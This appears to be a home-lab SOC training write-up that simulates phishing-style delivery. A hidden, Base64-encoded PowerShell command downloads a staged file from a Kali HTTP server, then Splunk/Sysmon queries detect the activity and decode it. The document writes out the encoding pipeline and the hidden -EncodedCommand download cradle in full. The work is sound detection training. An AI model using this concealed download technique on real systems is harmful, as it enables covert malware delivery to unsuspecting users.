# 03 — Live Attack 2: Phishing & Encoded PowerShell Payload Delivery

## Scenario Overview
This scenario simulates post-phishing execution on `WIN10`, where a hidden, Base64-encoded PowerShell command downloads a staged payload (`invoice.pdf`) from an attacker-controlled HTTP server (`192.168.56.104:8080`) into the user's `%TEMP%` directory.

- **MITRE ATT&CK Mapping:** `T1566.001` (Spearphishing Attachment — simulated vector), `T1059.001` (PowerShell), `T1027` (Obfuscated Files or Information), `T1105` (Ingress Tool Transfer)
- **Verdict:** **True Positive**

---

## 1. Staging C2 / Payload Server (Kali Linux — `192.168.56.104`)

### 1.1 Create Simulated Payload & Launch HTTP Server
```bash
echo "Simulated malicious payload downloaded after opening a phishing attachment" > invoice.pdf
python3 -m http.server 8080
```

### 1.2 Generate Base64 (UTF-16LE) Encoded PowerShell Command
PowerShell's `-EncodedCommand` parameter natively expects UTF-16 Little Endian (`UTF-16LE`) encoded strings wrapped in Base64:

```bash
echo -n 'Invoke-WebRequest -Uri "[http://192.168.56.104:8080/invoice.pdf](http://192.168.56.104:8080/invoice.pdf)" -OutFile "$env:TEMP\invoice.pdf"' \
  | iconv -f UTF-8 -t UTF-16LE \
  | base64 -w 0; echo
```

| Pipeline Component | Purpose |
| :--- | :--- |
| `echo -n '...'` | Outputs the raw `Invoke-WebRequest` command without a trailing newline. |
| `iconv -f UTF-8 -t UTF-16LE` | Converts standard Linux UTF-8 text into UTF-16LE required by PowerShell `-EncodedCommand`. |
| `base64 -w 0` | Encodes the byte stream into a single unbroken Base64 line (disabling line wrapping). |
| `; echo` | Appends a newline for clean terminal output. |

Generated Base64 payload:
```text
SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAALQBVAHIAaQAgACIAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4ANQA2AC4AMQAwADQAOgA4ADAAOAAwAC8AaQBuAHYAbwBpAGMAZQAuAHAAZABmACIAIAAtAE8AdQB0AEYAaQBsAGUAIAAiACQAZQBuAHYAOgBUAEUATQBQAFwAaQBuAHYAbwBpAGMAZQAuAHAAZABmACIA
```

---

## 2. Simulated Execution on Victim (`WIN10`)

```powershell
powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAALQBVAHIAaQAgACIAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4ANQA2AC4AMQAwADQAOgA4ADAAOAAwAC8AaQBuAHYAbwBpAGMAZQAuAHAAZABmACIAIAAtAE8AdQB0AEYAaQBsAGUAIAAiACQAZQBuAHYAOgBUAEUATQBQAFwAaQBuAHYAbwBpAGMAZQAuAHAAZABmACIA
```

| Flag | Adversary Purpose |
| :--- | :--- |
| `-NoProfile` | Bypasses user PowerShell profile scripts for faster execution and to avoid environment errors. |
| `-WindowStyle Hidden` | Conceals the PowerShell console window from the user during background execution. |
| `-EncodedCommand` | Passes obfuscated Base64 UTF-16LE instructions directly to the interpreter. |

On Kali's HTTP server, the download request succeeded with `HTTP 200 OK`:
```text
192.168.56.101 - - [08/Dec/2026 17:57:20] "GET /invoice.pdf HTTP/1.1" 200 -
```

---

## 3. Detection & Investigation in Splunk (SOC L1)

### 3.1 Detect Encoded PowerShell Execution (Sysmon Event ID 1)
```spl
index=sysmon host=WIN10 EventCode=1 Image="*\\powershell.exe" (CommandLine="*EncodedCommand*" OR CommandLine="*-enc*")
| table _time, host, User, ParentImage, Image, CommandLine, Hashes
```

**Finding:** Captured `powershell.exe` launching under `WIN10\testuser` with `-NoProfile -WindowStyle Hidden -EncodedCommand ...`, along with `ParentImage` (`explorer.exe` / `cmd.exe` / `powershell.exe`) and binary SHA256 hashes.

![Splunk Sysmon Event ID 1 Encoded PowerShell](../assets/images/14-splunk-phishing-sysmon-eid1.png)

### 3.2 Confirm Outbound Network Activity (Sysmon Event ID 3)
```spl
index=sysmon host=WIN10 EventCode=3 Image="*\\powershell.exe"
| table _time, User, Image, SourceIp, SourcePort, DestinationIp, DestinationPort, Protocol
```

**Finding:** Confirmed `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` initiated outbound TCP connections from `192.168.56.101` to `192.168.56.104:8080`.

![Splunk Sysmon Event ID 3 PowerShell Network Connection](../assets/images/15-splunk-phishing-sysmon-eid3.png)

### 3.3 Full Attack Chain Timeline Correlation (Sysmon Event IDs 1, 3 & 11)
```spl
index=sysmon host=WIN10 (EventCode=1 OR EventCode=3 OR EventCode=11)
| table _time, EventCode, EventDescription, Image, ParentImage, CommandLine, TargetFilename, DestinationIp, DestinationPort
| sort _time
```

**Finding:** Reconstructed the end-to-end delivery chain:
1. **`EventCode=1` (ProcessCreate):** Encoded `powershell.exe` execution.
2. **`EventCode=3` (NetworkConnect):** Outbound TCP connection `192.168.56.101` → `192.168.56.104:8080`.
3. **`EventCode=11` (FileCreate):** Payload written to `C:\Users\testuser\AppData\Local\Temp\invoice.pdf`.

![Splunk Full Attack Chain Correlation EID 1 3 11](../assets/images/16-splunk-phishing-timeline.png)

---

## 4. Payload Deobfuscation (SOC Analysis)

Extracting the Base64 argument from Splunk's `CommandLine` field and decoding it on Kali Linux:

```bash
echo "SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAALQBVAHIAaQAgACIAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4ANQA2AC4AMQAwADQAOgA4ADAAOAAwAC8AaQBuAHYAbwBpAGMAZQAuAHAAZABmACIAIAAtAE8AdQB0AEYAaQBsAGUAIAAiACQAZQBuAHYAOgBUAEUATQBQAFwAaQBuAHYAbwBpAGMAZQAuAHAAZABmACIA" | base64 -d | iconv -f UTF-16LE -t UTF-8; echo
```

**Decoded Output:**
```powershell
Invoke-WebRequest -Uri "[http://192.168.56.104:8080/invoice.pdf](http://192.168.56.104:8080/invoice.pdf)" -OutFile "$env:TEMP\invoice.pdf"
```

![Kali HTTP Server Log and Base64 Payload Decoding](../assets/images/17-kali-http-and-base64-decode.png)

---

## 5. Summary & Classification

- **Verdict:** True Positive
- **Key IoCs:** Staging IP `192.168.56.104:8080`, URL `http://192.168.56.104:8080/invoice.pdf`, dropped file path `C:\Users\testuser\AppData\Local\Temp\invoice.pdf`.
- **MITRE ATT&CK:** `T1566.001`, `T1059.001`, `T1027`, `T1105`.
